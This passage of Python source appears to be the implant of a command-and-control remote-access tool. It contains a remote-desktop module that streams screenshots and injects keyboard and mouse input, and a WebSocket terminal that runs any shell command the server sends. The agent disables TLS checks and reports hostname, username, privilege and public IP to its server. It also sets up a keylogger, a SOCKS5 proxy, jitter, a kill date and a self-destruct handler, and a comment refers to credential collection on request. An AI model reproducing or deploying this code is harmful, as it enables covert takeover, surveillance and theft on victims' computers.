                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    timeout=60,
                    shell=True
                )
                
                return {{
                    'status': 'success',
                    'message': 'Runner script executed',
                    'stdout': result.stdout,
                    'stderr': result.stderr,
                    'returncode': result.returncode
                }}
            except Exception as e:
                return {{
                    'status': 'error',
                    'message': str(e)
                }}
            


# ======================
# Remote Desktop Handler (HIGH-PERFORMANCE VERSION)
# ======================
class RemoteDesktopHandler:
    KEY_MAP = {{
        'Enter': 'enter',
        'Backspace': 'backspace',
        'Tab': 'tab',
        'Escape': 'esc',
        ' ': 'space',
        'ArrowUp': 'up',
        'ArrowDown': 'down',
        'ArrowLeft': 'left',
        'ArrowRight': 'right',
        'Delete': 'delete',
        'Home': 'home',
        'End': 'end',
        'PageUp': 'pageup',
        'PageDown': 'pagedown',
        'Insert': 'insert',
        'CapsLock': 'capslock',
        'Meta': 'command' if platform.system() == 'Darwin' else 'win',
        'OS': 'command' if platform.system() == 'Darwin' else 'win',
        'ContextMenu': 'apps',
        'F1': 'f1', 'F2': 'f2', 'F3': 'f3', 'F4': 'f4',
        'F5': 'f5', 'F6': 'f6', 'F7': 'f7', 'F8': 'f8',
        'F9': 'f9', 'F10': 'f10', 'F11': 'f11', 'F12': 'f12',
    }}

    def __init__(self, agent_id, crypto, server_url, config):
        self.agent_id = agent_id
        self.crypto = crypto
        self.config = config
        self.server_url = server_url
        self.socket = None
        self.connected = False
        self.screenshot_thread = None
        self.screenshot_running = False
        self.quality = 'medium'
        self.fps = 5
        self.screenshot_interval = 0.2
        self.monitor_index = 1
        self.monitor_bounds = {{'left': 0, 'top': 0, 'width': 1920, 'height': 1080}}
        self.last_screenshot_hash = None
        self.skip_identical_frames = True
        self._input_lock = threading.Lock()
        try:
            pyautogui.PAUSE = 0
            pyautogui.MINIMUM_DURATION = 0
            pyautogui.MINIMUM_SLEEP = 0
        except Exception:
            pass
        self._setup_logger()

    def _setup_logger(self):
        self.logger = logging.getLogger('remote_desktop')
        self.logger.setLevel(logging.DEBUG)
        if not self.logger.handlers:
            handler = logging.StreamHandler()
            handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))
            self.logger.addHandler(handler)

    def _get_monitors_info(self):
        monitors_list = []
        try:
            import mss
            with mss.mss() as sct:
                for idx, m in enumerate(sct.monitors):
                    label = "All Monitors" if idx == 0 else f"Display {{idx}} ({{m['width']}}x{{m['height']}})"
                    monitors_list.append({{
                        'index': idx,
                        'label': label,
                        'width': m['width'],
                        'height': m['height'],
                        'left': m['left'],
                        'top': m['top']
                    }})
                sel_idx = self.monitor_index if 0 <= self.monitor_index < len(sct.monitors) else (1 if len(sct.monitors) > 1 else 0)
                self.monitor_index = sel_idx
                sel = sct.monitors[sel_idx]
                self.monitor_bounds = {{
                    'left': sel['left'],
                    'top': sel['top'],
                    'width': sel['width'],
                    'height': sel['height']
                }}
                return self.monitor_bounds['width'], self.monitor_bounds['height'], monitors_list
        except Exception:
            try:
                w, h = pyautogui.size()
            except Exception:
                w, h = 1920, 1080
            self.monitor_bounds = {{'left': 0, 'top': 0, 'width': w, 'height': h}}
            monitors_list = [{{'index': 1, 'label': f"Display 1 ({{w}}x{{h}})", 'width': w, 'height': h, 'left': 0, 'top': 0}}]
            return w, h, monitors_list

    def _emit_screen_info(self):
        try:
            screen_width, screen_height, monitors_list = self._get_monitors_info()
            if self.socket and self.socket.connected:
                self.socket.emit('screen_info', {{
                    'agent_id': self.agent_id,
                    'width': screen_width,
                    'height': screen_height,
                    'scale_x': SCALE_X,
                    'scale_y': SCALE_Y,
                    'monitor_index': self.monitor_index,
                    'monitors': monitors_list,
                    'quality': self.quality,
                    'fps': self.fps
                }}, namespace='/remote_desktop')
                self.socket.emit('scale_factors', {{
                    'agent_id': self.agent_id,
                    'scale_x': SCALE_X,
                    'scale_y': SCALE_Y
                }}, namespace='/remote_desktop')
        except Exception as screen_error:
            self.logger.error(f"Failed to send screen info: {{str(screen_error)}}")

    def _map_coords(self, x, y):
        b = self.monitor_bounds
        w = max(1, b.get('width', 1920))
        h = max(1, b.get('height', 1080))
        clamped_x = int(max(0, min(float(x), w - 1))) + int(b.get('left', 0))
        clamped_y = int(max(0, min(float(y), h - 1))) + int(b.get('top', 0))
        return clamped_x, clamped_y

    def connect(self, quality=None, fps=None):
        if quality in ('low', 'medium', 'high', 'ultra'):
            self.quality = quality
        if fps and isinstance(fps, (int, float)) and 1 <= fps <= 30:
            self.fps = int(fps)
            self.screenshot_interval = max(0.05, 1.0 / self.fps)

        if self.connected and self.socket and self.socket.connected:
            self.logger.info("Remote Desktop already connected — refreshing keyframe & screen_info")
            self.last_screenshot_hash = None
            self._emit_screen_info()
            self.start_screenshot_stream()
            return True

        self.disconnect()

        try:
            self.logger.info(f"Connecting to Remote Desktop WebSocket at {{self.server_url}}")
            self.socket = socketio.Client(
                ssl_verify=False,
                reconnection=True,
                reconnection_attempts=10,
                reconnection_delay=1500,
                logger=False,
                engineio_logger=False
            )
            connected_event = threading.Event()

            @self.socket.on('connect', namespace='/remote_desktop')
            def on_connect():
                self.logger.info("Remote Desktop WebSocket connected")
                try:
                    auth_data = {{
                        'agent_id': self.agent_id,
                        'auth_token': self.crypto.encrypt({{
                            'agent_id': self.agent_id,
                            'timestamp': int(time.time())
                        }})
                    }}
                    self.socket.emit('agent_connect', auth_data, namespace='/remote_desktop')
                    self.connected = True
                    self.last_screenshot_hash = None
                    self._emit_screen_info()
                    self.start_screenshot_stream()
                    connected_event.set()
                except Exception as auth_error:
                    self.logger.error(f"Failed to authenticate: {{str(auth_error)}}")
                    self.disconnect()

            @self.socket.on('disconnect', namespace='/remote_desktop')
            def on_disconnect():
                self.logger.warning("Remote Desktop WebSocket disconnected")
                self.connected = False
                self.stop_screenshot_stream()

            @self.socket.on('connect_error', namespace='/remote_desktop')
            def on_connect_error(data):
                self.logger.error(f"Remote Desktop connection error: {{data}}")
                self.connected = False
                self.stop_screenshot_stream()

            @self.socket.on('change_quality', namespace='/remote_desktop')
            def on_change_quality(data):
                q = data.get('quality', 'medium')
                if q in ('low', 'medium', 'high', 'ultra'):
                    self.quality = q
                self.last_screenshot_hash = None

            @self.socket.on('change_fps', namespace='/remote_desktop')
            def on_change_fps(data):
                try:
                    new_fps = int(data.get('fps', 5))
                    if 1 <= new_fps <= 30:
                        self.fps = new_fps
                        self.screenshot_interval = max(0.05, 1.0 / self.fps)
                        self.last_screenshot_hash = None
                except Exception:
                    pass

            @self.socket.on('change_monitor', namespace='/remote_desktop')
            def on_change_monitor(data):
                try:
                    self.monitor_index = int(data.get('monitor_index', 1))
                    self.last_screenshot_hash = None
                    self._emit_screen_info()
                except Exception:
                    pass

            @self.socket.on('request_keyframe', namespace='/remote_desktop')
            def on_request_keyframe(data=None):
                self.last_screenshot_hash = None
                self._emit_screen_info()

            @self.socket.on('stop_screenshots', namespace='/remote_desktop')
            def on_stop_screenshots(data):
                self.logger.info("Stopping screenshot stream")
                self.stop_screenshot_stream()
                self.connected = False

            @self.socket.on('ping', namespace='/remote_desktop')
            def on_ping(data):
                try:
                    self.socket.emit('pong', {{'timestamp': int(time.time())}}, namespace='/remote_desktop')
                except Exception:
                    pass

            @self.socket.on('mouse_move', namespace='/remote_desktop')
            def on_mouse_move(data):
                try:
                    x, y = data.get('x'), data.get('y')
                    if x is not None and y is not None:
                        sx, sy = self._map_coords(x, y)
                        with self._input_lock:
                            pyautogui.moveTo(sx, sy, _pause=False)
                            if sys.platform == 'win32':
                                try:
                                    ctypes.windll.user32.mouse_event(0x0001, 0, 0, 0, 0)
                                except Exception:
                                    pass
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Mouse move failed: {{str(e)}}")

            @self.socket.on('mouse_click', namespace='/remote_desktop')
            def on_mouse_click(data):
                try:
                    x, y = data.get('x'), data.get('y')
                    button = data.get('button', 'left')
                    clicks = int(data.get('clicks', 1))
                    if x is not None and y is not None:
                        sx, sy = self._map_coords(x, y)
                        with self._input_lock:
                            pyautogui.click(sx, sy, clicks=clicks, button=button, _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Mouse click failed: {{str(e)}}")

            @self.socket.on('mouse_dblclick', namespace='/remote_desktop')
            def on_mouse_dblclick(data):
                try:
                    x, y = data.get('x'), data.get('y')
                    button = data.get('button', 'left')
                    if x is not None and y is not None:
                        sx, sy = self._map_coords(x, y)
                        with self._input_lock:
                            pyautogui.doubleClick(sx, sy, button=button, _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Mouse dblclick failed: {{str(e)}}")

            @self.socket.on('mouse_down', namespace='/remote_desktop')
            def on_mouse_down(data):
                try:
                    x, y = data.get('x'), data.get('y')
                    button = data.get('button', 'left')
                    if x is not None and y is not None:
                        sx, sy = self._map_coords(x, y)
                        with self._input_lock:
                            pyautogui.moveTo(sx, sy, _pause=False)
                            pyautogui.mouseDown(sx, sy, button=button, _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Mouse down failed: {{str(e)}}")

            @self.socket.on('mouse_up', namespace='/remote_desktop')
            def on_mouse_up(data):
                try:
                    x, y = data.get('x'), data.get('y')
                    button = data.get('button', 'left')
                    if x is not None and y is not None:
                        sx, sy = self._map_coords(x, y)
                        with self._input_lock:
                            pyautogui.mouseUp(sx, sy, button=button, _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Mouse up failed: {{str(e)}}")

            @self.socket.on('mouse_scroll', namespace='/remote_desktop')
            def on_mouse_scroll(data):
                try:
                    x, y = data.get('x'), data.get('y')
                    direction = data.get('direction', 'down')
                    amount = int(data.get('amount', 3))
                    if x is not None and y is not None:
                        sx, sy = self._map_coords(x, y)
                        clicks = -abs(amount) if direction == 'down' else abs(amount)
                        with self._input_lock:
                            pyautogui.scroll(clicks, x=sx, y=sy, _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Mouse scroll failed: {{str(e)}}")

            @self.socket.on('keyboard_press', namespace='/remote_desktop')
            def on_keyboard_press(data):
                try:
                    key = data.get('key')
                    if not key:
                        return
                    if key in ('Shift', 'Control', 'Alt'):
                        mod_map = {{'Shift': 'shift', 'Control': 'ctrl', 'Alt': 'alt'}}
                        with self._input_lock:
                            pyautogui.keyDown(mod_map[key], _pause=False)
                        return

                    ctrl = bool(data.get('ctrlKey'))
                    alt = bool(data.get('altKey'))
                    shift = bool(data.get('shiftKey'))
                    mapped = self.KEY_MAP.get(key) or (key.lower() if len(key) == 1 else key.lower())

                    with self._input_lock:
                        if ctrl or alt:
                            combo = []
                            if ctrl: combo.append('ctrl')
                            if alt: combo.append('alt')
                            if shift and len(key) > 1: combo.append('shift')
                            combo.append(mapped)
                            pyautogui.hotkey(*combo, _pause=False)
                        elif len(key) == 1:
                            pyautogui.write(key, interval=0, _pause=False)
                        else:
                            pyautogui.press(mapped, _pause=False)
                    self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Keyboard press failed: {{str(e)}}")

            @self.socket.on('keyboard_release', namespace='/remote_desktop')
            def on_keyboard_release(data):
                try:
                    key = data.get('key')
                    if key in ('Shift', 'Control', 'Alt'):
                        mod_map = {{'Shift': 'shift', 'Control': 'ctrl', 'Alt': 'alt'}}
                        with self._input_lock:
                            pyautogui.keyUp(mod_map[key], _pause=False)
                except Exception as e:
                    self.logger.error(f"Keyboard release failed: {{str(e)}}")

            @self.socket.on('keyboard_type', namespace='/remote_desktop')
            def on_keyboard_type(data):
                try:
                    text = data.get('text', '')
                    press_enter = bool(data.get('enter', False))
                    if text:
                        with self._input_lock:
                            pyautogui.write(text, interval=0.01, _pause=False)
                            if press_enter:
                                pyautogui.press('enter', _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Keyboard type failed: {{str(e)}}")

            @self.socket.on('keyboard_hotkey', namespace='/remote_desktop')
            def on_keyboard_hotkey(data):
                try:
                    keys = data.get('keys', [])
                    if isinstance(keys, list) and keys:
                        with self._input_lock:
                            pyautogui.hotkey(*[str(k).lower() for k in keys], _pause=False)
                        self.last_screenshot_hash = None
                except Exception as e:
                    self.logger.error(f"Keyboard hotkey failed: {{str(e)}}")

            from urllib.parse import urlparse
            parsed_url = urlparse(self.server_url)
            base_url = f"{{parsed_url.scheme}}://{{parsed_url.netloc}}"
            socketio_path = f"{{parsed_url.path}}/socket.io" if parsed_url.path and parsed_url.path != '/' else '/socket.io'

            self.logger.info(f"Connecting to base_url: {{base_url}}, socketio_path: {{socketio_path}}")

            self.socket.connect(
                base_url,
                socketio_path=socketio_path,
                headers={{
                    'User-Agent': self.config.USER_AGENT,
                    'X-Agent-ID': self.agent_id
                }},
                namespaces=['/remote_desktop'],
                wait_timeout=10
            )
            connected_event.wait(5)
            return True
        except Exception as e:
            self.logger.error(f"Remote Desktop connection failed: {{str(e)}}")
            return False

    def start_screenshot_stream(self):
        if self.screenshot_running and self.screenshot_thread and self.screenshot_thread.is_alive():
            return
        self.screenshot_running = True
        self.screenshot_thread = threading.Thread(target=self._screenshot_loop, daemon=True)
        self.screenshot_thread.start()
        self.logger.info("Screenshot stream started")

    def stop_screenshot_stream(self):
        if not self.screenshot_running:
            return
        self.screenshot_running = False
        if self.screenshot_thread and self.screenshot_thread.is_alive() and threading.current_thread() != self.screenshot_thread:
            self.screenshot_thread.join(timeout=1.5)
        self.screenshot_thread = None
        self.logger.info("Screenshot stream stopped")

    def _encode_pil_image(self, img):
        resample_filter = getattr(Image, 'BILINEAR', Image.NEAREST)
        if self.quality == 'low':
            new_w = max(1, int(img.width * 0.5))
            new_h = max(1, int(img.height * 0.5))
            img = img.resize((new_w, new_h), resample_filter)
            q = 55
        elif self.quality == 'high':
            q = 82
        elif self.quality == 'ultra':
            q = 92
        else:  # medium
            new_w = max(1, int(img.width * 0.75))
            new_h = max(1, int(img.height * 0.75))
            img = img.resize((new_w, new_h), resample_filter)
            q = 70

        buffered = io.BytesIO()
        img.save(buffered, format="JPEG", quality=q)
        return base64.b64encode(buffered.getvalue()).decode('utf-8')

    def _screenshot_loop(self):
        consecutive_errors = 0
        max_consecutive_errors = 8
        sct = None
        try:
            import mss
            sct = mss.mss()
        except Exception:
            sct = None

        try:
            while self.screenshot_running and self.connected:
                t_start = time.time()
                try:
                    screenshot_data = self._take_screenshot(sct=sct)
                    if screenshot_data and self.socket and self.connected:
                        if self.skip_identical_frames:
                            # Fast sample hash to avoid hashing huge strings on every frame
                            step = max(1, len(screenshot_data) // 4096)
                            current_hash = hash(screenshot_data[::step])
                            if current_hash == self.last_screenshot_hash:
                                elapsed = time.time() - t_start
                                time.sleep(max(0.02, self.screenshot_interval - elapsed))
                                continue
                            self.last_screenshot_hash = current_hash

                        if self.socket and self.socket.connected:
                            self.socket.emit('screenshot_update', {{
                                'agent_id': self.agent_id,
                                'screenshot': screenshot_data,
                                'format': 'jpeg'
                            }}, namespace='/remote_desktop')
                            consecutive_errors = 0
                        else:
                            break
                except Exception as e:
                    consecutive_errors += 1
                    self.logger.error(f"Screenshot loop error ({{consecutive_errors}}/{{max_consecutive_errors}}): {{str(e)}}")
                    if consecutive_errors >= max_consecutive_errors:
                        break

                elapsed = time.time() - t_start
                time.sleep(max(0.02, self.screenshot_interval - elapsed))
        finally:
            if sct is not None:
                try:
                    sct.close()
                except Exception:
                    pass

    def _take_screenshot(self, sct=None):
        """Take screenshot using persistent MSS instance and fast bilinear JPEG encoding"""
        try:
            if sct is not None:
                monitors = sct.monitors
                idx = self.monitor_index if 0 <= self.monitor_index < len(monitors) else (1 if len(monitors) > 1 else 0)
                mon = monitors[idx]
                self.monitor_bounds = {{
                    'left': mon['left'],
                    'top': mon['top'],
                    'width': mon['width'],
                    'height': mon['height']
                }}
                raw = sct.grab(mon)
                img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
                return self._encode_pil_image(img)

            import mss
            with mss.mss() as temp_sct:
                monitors = temp_sct.monitors
                idx = self.monitor_index if 0 <= self.monitor_index < len(monitors) else (1 if len(monitors) > 1 else 0)
                mon = monitors[idx]
                self.monitor_bounds = {{
                    'left': mon['left'],
                    'top': mon['top'],
                    'width': mon['width'],
                    'height': mon['height']
                }}
                raw = temp_sct.grab(mon)
                img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
                return self._encode_pil_image(img)
        except Exception:
            try:
                screenshot = pyautogui.screenshot()
                if screenshot.mode != 'RGB':
                    screenshot = screenshot.convert('RGB')
                self.monitor_bounds = {{
                    'left': 0,
                    'top': 0,
                    'width': screenshot.width,
                    'height': screenshot.height
                }}
                return self._encode_pil_image(screenshot)
            except Exception as e:
                if platform.system() == 'Darwin' and Image is not None:
                    try:
                        tmp_shot = os.path.join(tempfile.gettempdir(), f"glycon_rd_{{os.getpid()}}.jpg")
                        subprocess.run(['screencapture', '-x', '-t', 'jpg', tmp_shot], timeout=3, check=True)
                        if os.path.exists(tmp_shot):
                            with Image.open(tmp_shot) as im:
                                rgb_im = im.convert('RGB')
                                self.monitor_bounds = {{'left': 0, 'top': 0, 'width': rgb_im.width, 'height': rgb_im.height}}
                                encoded = self._encode_pil_image(rgb_im)
                            try:
                                os.remove(tmp_shot)
                            except Exception:
                                pass
                            return encoded
                    except Exception:
                        pass
                self.logger.error(f"Fallback screenshot failed: {{str(e)}}")
                return None

    def disconnect(self):
        self.stop_screenshot_stream()
        if self.socket:
            try:
                self.socket.disconnect()
            except Exception as e:
                self.logger.error(f"Disconnect error: {{str(e)}}")
            self.socket = None
        self.connected = False

# ======================
# WebSocket Client
# ======================
class WebSocketClient:
    def __init__(self, agent_id, crypto, server_url, config, namespace):
        self.agent_id = agent_id
        self.crypto = crypto
        self.config = config
        self.namespace = namespace
        self.server_url = server_url
        self.socket = None
        self.connected = False
        self.current_dir = os.getcwd()
        self.keep_alive_running = False
        self._setup_logger()
        self._connection_timeout = 10  # seconds
        self.running_processes = {{}}  # Track running subprocesses for async execution

    def _setup_logger(self):
        self.logger = logging.getLogger('websocket')
        self.logger = logging.getLogger('agent')
        self.logger.setLevel(logging.DEBUG)
        handler = logging.StreamHandler()
        handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))
        self.logger.addHandler(handler)

    @staticmethod
    def _decode_bytes(raw_bytes):
        if not raw_bytes:
            return ''
        if isinstance(raw_bytes, str):
            return raw_bytes
        for enc in ('utf-8', 'cp850', 'cp1252', 'latin-1'):
            try:
                return raw_bytes.decode(enc)
            except Exception:
                continue
        return raw_bytes.decode('utf-8', errors='replace')

    def _setup_event_handlers(self):
        """Setup all WebSocket event handlers"""
        if self.namespace == '/terminal':
            @self.socket.on('execute_command', namespace='/terminal')
            def on_command(data):
                try:
                    cmd_str = data.get('command', '')
                    self.logger.info(f"Executing command: {{cmd_str}}")
                    result = self._execute_command(cmd_str)
                    if result is not None:
                        response = {{
                            'agent_id': self.agent_id,
                            'output': result.get('output', ''),
                            'error': result.get('error', ''),
                            'current_dir': result.get('current_dir', self.current_dir),
                            'returncode': result.get('returncode', 0)
                        }}
                        self.socket.emit('command_result', response, namespace='/terminal')
                except Exception as e:
                    self.logger.error(f"Command handling failed: {{str(e)}}")
                    self.socket.emit('command_result', {{
                        'agent_id': self.agent_id,
                        'error': f"Command processing error: {{str(e)}}",
                        'current_dir': self.current_dir
                    }}, namespace='/terminal')

            @self.socket.on('get_current_dir', namespace='/terminal')
            def on_get_current_dir(data=None):
                self.socket.emit('command_result', {{
                    'agent_id': self.agent_id,
                    'output': '',
                    'error': '',
                    'current_dir': self.current_dir
                }}, namespace='/terminal')

            @self.socket.on('kill_process', namespace='/terminal')
            def on_kill_process(data):
                """Kill a running process by ID"""
                process_id = data.get('process_id')

                if process_id == 'ALL':
                    self._log_info("[SocketIO] Killing all running processes")
                    _kill_all_processes()
                    self.running_processes.clear()
                    self.socket.emit('command_result', {{
                        'agent_id': self.agent_id,
                        'output': '[+] All background processes terminated.',
                        'error': '',
                        'current_dir': self.current_dir,
                        'cleared_all_pids': True
                    }}, namespace='/terminal')
                    return

                if process_id and process_id in self.running_processes:
                    try:
                        proc_info = self.running_processes[process_id]
                        proc_info['process'].kill()
                        del self.running_processes[process_id]
                        _unregister_process(process_id)
                        self.socket.emit('command_result', {{
                            'agent_id': self.agent_id,
                            'output': f"[+] Process {{process_id}} terminated.",
                            'error': '',
                            'current_dir': self.current_dir,
                            'finished_pid': process_id
                        }}, namespace='/terminal')
                    except Exception as e:
                        self.logger.error(f"Failed to kill process: {{str(e)}}")
                else:
                    self.socket.emit('command_result', {{
                        'agent_id': self.agent_id,
                        'output': '',
                        'error': f"Process {{process_id}} not found or already finished",
                        'current_dir': self.current_dir,
                        'finished_pid': process_id
                    }}, namespace='/terminal')

            @self.socket.on('list_processes', namespace='/terminal')
            def on_list_processes(data):
                """List all running processes"""
                process_list = []
                for pid, info in list(self.running_processes.items()):
                    process_list.append({{
                        'id': pid,
                        'command': info['command'],
                        'start_time': info['start_time']
                    }})
                self.socket.emit('process_list', {{'processes': process_list}}, namespace='/terminal')

            @self.socket.on('force_kill', namespace='/terminal')
            def on_force_kill(data):
                self._log_info("[!] Received forced kill command")
                self._immediate_self_destruct()

            @self.socket.on('stop_keep_alive', namespace='/terminal')
            def on_stop_keep_alive(data):
                self._log_info("[!] Received stop keep-alive command")
                self.keep_alive_running = False

    def connect(self):
        if self.connected and self.socket and self.socket.connected:
            if self.namespace == '/terminal':
                try:
                    self.socket.emit('command_result', {{
                        'agent_id': self.agent_id,
                        'output': '',
                        'error': '',
                        'current_dir': self.current_dir
                    }}, namespace='/terminal')
                except Exception:
                    pass
            return True

        self.disconnect()

        try:
            self.logger.info(f"Connecting to WebSocket at {{self.server_url}} namespace {{self.namespace}}")

            self.socket = socketio.Client(
                ssl_verify=False,
                reconnection=True,
                reconnection_attempts=0,
                reconnection_delay=3000,
                logger=False,
                engineio_logger=False
            )

            self._setup_event_handlers()
            connection_timeout = 10
            connected_event = threading.Event()

            @self.socket.on('connect', namespace=self.namespace)
            def on_connect():
                self.logger.info(f"WebSocket connected on {{self.namespace}}, authenticating...")
                try:
                    auth_data = {{
                        'agent_id': self.agent_id,
                        'auth_token': self.crypto.encrypt({{
                            'agent_id': self.agent_id,
                            'timestamp': int(time.time())
                        }})
                    }}
                    self.socket.emit('agent_connect', auth_data, namespace=self.namespace)
                    self.connected = True
                    if self.namespace == '/terminal':
                        self.socket.emit('command_result', {{
                            'agent_id': self.agent_id,
                            'output': '',
                            'error': '',
                            'current_dir': self.current_dir
                        }}, namespace='/terminal')
                    connected_event.set()
                except Exception as e:
                    self.logger.error(f"Authentication failed: {{str(e)}}")

            @self.socket.on('disconnect', namespace=self.namespace)
            def on_disconnect():
                self.logger.warning(f"WebSocket disconnected from {{self.namespace}}")
                self.connected = False

            def keep_alive_loop():
                while self.connected:
                    try:
                        self.socket.emit('keep_alive', {{'agent_id': self.agent_id}}, namespace=self.namespace)
                    except Exception:
                        pass
                    time.sleep(25)
            threading.Thread(target=keep_alive_loop, daemon=True).start()

            from urllib.parse import urlparse
            parsed_url = urlparse(self.server_url)
            base_url = f"{{parsed_url.scheme}}://{{parsed_url.netloc}}"
            socketio_path = f"{{parsed_url.path}}/socket.io" if parsed_url.path and parsed_url.path != '/' else '/socket.io'

            self.socket.connect(
                base_url,
                socketio_path=socketio_path,
                headers={{
                    'User-Agent': self.config.USER_AGENT,
                    'X-Agent-ID': self.agent_id
                }},
                namespaces=[self.namespace],
                wait_timeout=10
            )

            if not connected_event.wait(connection_timeout):
                self.logger.error("WebSocket connection timed out")
                return False

            self.logger.info("WebSocket connection established successfully")
            return True

        except Exception as e:
            self.logger.error(f"WebSocket connection failed: {{str(e)}}")
        return False

    def _execute_command(self, command):
        try:
            cmd_stripped = (command or '').strip()
            if not cmd_stripped:
                return {{'output': '', 'error': '', 'current_dir': self.current_dir}}

            self.logger.info(f"Executing: {{cmd_stripped}}")
            cmd_lower = cmd_stripped.lower()

            # Handle directory change commands (cd, cd /d, cd.., cd\, drive letters like C: or D:)
            is_drive_switch = (
                platform.system() == 'Windows'
                and len(cmd_stripped) == 2
                and cmd_stripped[0].isalpha()
                and cmd_stripped[1] == ':'
            )
            if is_drive_switch or cmd_lower in ('cd', 'chdir', 'cd..', 'cd\\', 'cd/') or cmd_lower.startswith(('cd ', 'chdir ')):
                try:
                    if is_drive_switch:
                        target_dir = cmd_stripped + '\\'
                    elif cmd_lower in ('cd', 'chdir'):
                        if platform.system() == 'Windows':
                            return {{'output': self.current_dir, 'error': '', 'current_dir': self.current_dir}}
                        target_dir = os.path.expanduser('~')
                    elif cmd_lower == 'cd..':
                        target_dir = '..'
                    elif cmd_lower in ('cd\\', 'cd/'):
                        target_dir = '\\' if platform.system() == 'Windows' else '/'
                    else:
                        raw_arg = cmd_stripped.split(None, 1)[1].strip()
                        if raw_arg.lower().startswith('/d '):
                            raw_arg = raw_arg[3:].strip()
                        target_dir = os.path.expanduser(os.path.expandvars(raw_arg.strip('"')))

                    if not os.path.isabs(target_dir):
                        target_dir = os.path.abspath(os.path.join(self.current_dir, target_dir))
                    os.chdir(target_dir)
                    self.current_dir = os.getcwd()
                    return {{
                        'output': '',
                        'error': '',
                        'current_dir': self.current_dir
                    }}
                except Exception as e:
                    return {{
                        'output': '',
                        'error': str(e),
                        'current_dir': self.current_dir
                    }}

            process_id = str(random.randint(10000, 99999))
            proc = subprocess.Popen(
                cmd_stripped,
                shell=True,
                cwd=self.current_dir,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE
            )

            # Fast path: wait up to 1.5s synchronously so standard commands finish in a single round-trip
            try:
                out_bytes, err_bytes = proc.communicate(timeout=1.5)
                return {{
                    'output': self._decode_bytes(out_bytes),
                    'error': self._decode_bytes(err_bytes),
                    'current_dir': self.current_dir,
                    'returncode': proc.returncode
                }}
            except subprocess.TimeoutExpired:
                pass

            # Long-running command: register and monitor asynchronously
            self.running_processes[process_id] = {{
                'process': proc,
                'command': cmd_stripped,
                'start_time': time.time()
            }}
            _register_process(process_id, proc, cmd_stripped)

            if self.socket and self.connected:
                try:
                    self.socket.emit('command_result', {{
                        'agent_id': self.agent_id,
                        'output': '',
                        'error': '',
                        'current_dir': self.current_dir,
                        'running': True,
                        'process_id': process_id
                    }}, namespace='/terminal')
                except Exception as e:
                    self.logger.error(f"Failed to emit running status: {{str(e)}}")

            def monitor_process(pid, proc_obj):
                try:
                    out_bytes, err_bytes = proc_obj.communicate(timeout=300)
                    returncode = proc_obj.returncode
                    if self.socket and self.connected:
                        self.socket.emit('command_result', {{
                            'agent_id': self.agent_id,
                            'output': self._decode_bytes(out_bytes),
                            'error': self._decode_bytes(err_bytes),
                            'current_dir': self.current_dir,
                            'returncode': returncode,
                            'finished_pid': pid
                        }}, namespace='/terminal')
                except subprocess.TimeoutExpired:
                    proc_obj.kill()
                    out_bytes, err_bytes = proc_obj.communicate()
                    if self.socket and self.connected:
                        self.socket.emit('command_result', {{
                            'agent_id': self.agent_id,
                            'output': self._decode_bytes(out_bytes),
                            'error': f"Process {{pid}} timed out after 300 seconds",
                            'current_dir': self.current_dir,
                            'returncode': -1,
                            'finished_pid': pid
                        }}, namespace='/terminal')
                except Exception as e:
                    self.logger.error(f"Error monitoring process: {{str(e)}}")
                finally:
                    self.running_processes.pop(pid, None)
                    _unregister_process(pid)

            threading.Thread(target=monitor_process, args=(process_id, proc), daemon=True).start()
            return None

        except Exception as e:
            return {{
                'error': str(e),
                'current_dir': self.current_dir
            }}

    def disconnect(self):
        if self.socket:
            try:
                self.logger.info("Disconnecting WebSocket")
                self.socket.disconnect()
                self.socket = None
            except Exception as e:
                self.logger.error(f"Disconnect error: {{str(e)}}")
        self.connected = False

# ======================
# Main Agent Class
# ======================
class Agent:
    def __init__(self):
        self.config = Config()
        self.crypto = Crypto(self.config.AES_KEY, self.config.AES_IV)
        self.agent_id = self._generate_agent_id()
        self._setup_logger()
        self.socks_proxy = SOCKS5Proxy(self.config.SOCKS5_PORT)
        self.keylogger = Keylogger()
        self.ws_client = None
        self.last_checkin = 0
        self.jitter = 0.3
        self._initial_checkin = None
        self._checkin_count = 0
        self._running = True
        self._executed_task_ids = set()

    def _setup_logger(self):
        self.logger = logging.getLogger('agent')
        self.logger.setLevel(logging.DEBUG)
        handler = logging.StreamHandler()
        handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))
        self.logger.addHandler(handler)

    def _log(self, level, message):
        if level == 'debug':
            self.logger.debug(message)
        elif level == 'info':
            self.logger.info(message)
        elif level == 'warning':
            self.logger.warning(message)
        elif level == 'error':
            self.logger.error(message)

    def _log_error(self, message):
        self.logger.error(message)

    def _log_info(self, message):
        self.logger.info(message)

    def _generate_agent_id(self):
        import hashlib
        import socket
        import time
        hostname = platform.node()
        try:
            ip = socket.gethostbyname(hostname)
        except Exception:
            ip = "127.0.0.1"
        timestamp = str(time.time())
        raw_string = hostname + "-" + ip + "-" + timestamp
        return hashlib.md5(raw_string.encode()).hexdigest()

    def _get_checkin_data(self):
        try:
            ip = requests.get('https://api.ipify.org', timeout=5).text
        except:
            ip = "unknown"
        data = {{
            "agent_id": self.agent_id,
            "hostname": platform.node(),
            "username": _get_safe_username(),
            "os": platform.platform(),
            "privilege": _get_safe_privilege(),
            "ip": ip,
            "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S %Z'),
            "checkin_interval": self.config.CHECKIN_INTERVAL,
            "killdate": self.config.KILLDATE if self.config.KILLDATE_ENABLED else None
        }}

        # Remove automatic credential collection from checkin
        # Credentials will now be collected only when explicitly requested via tasks
        
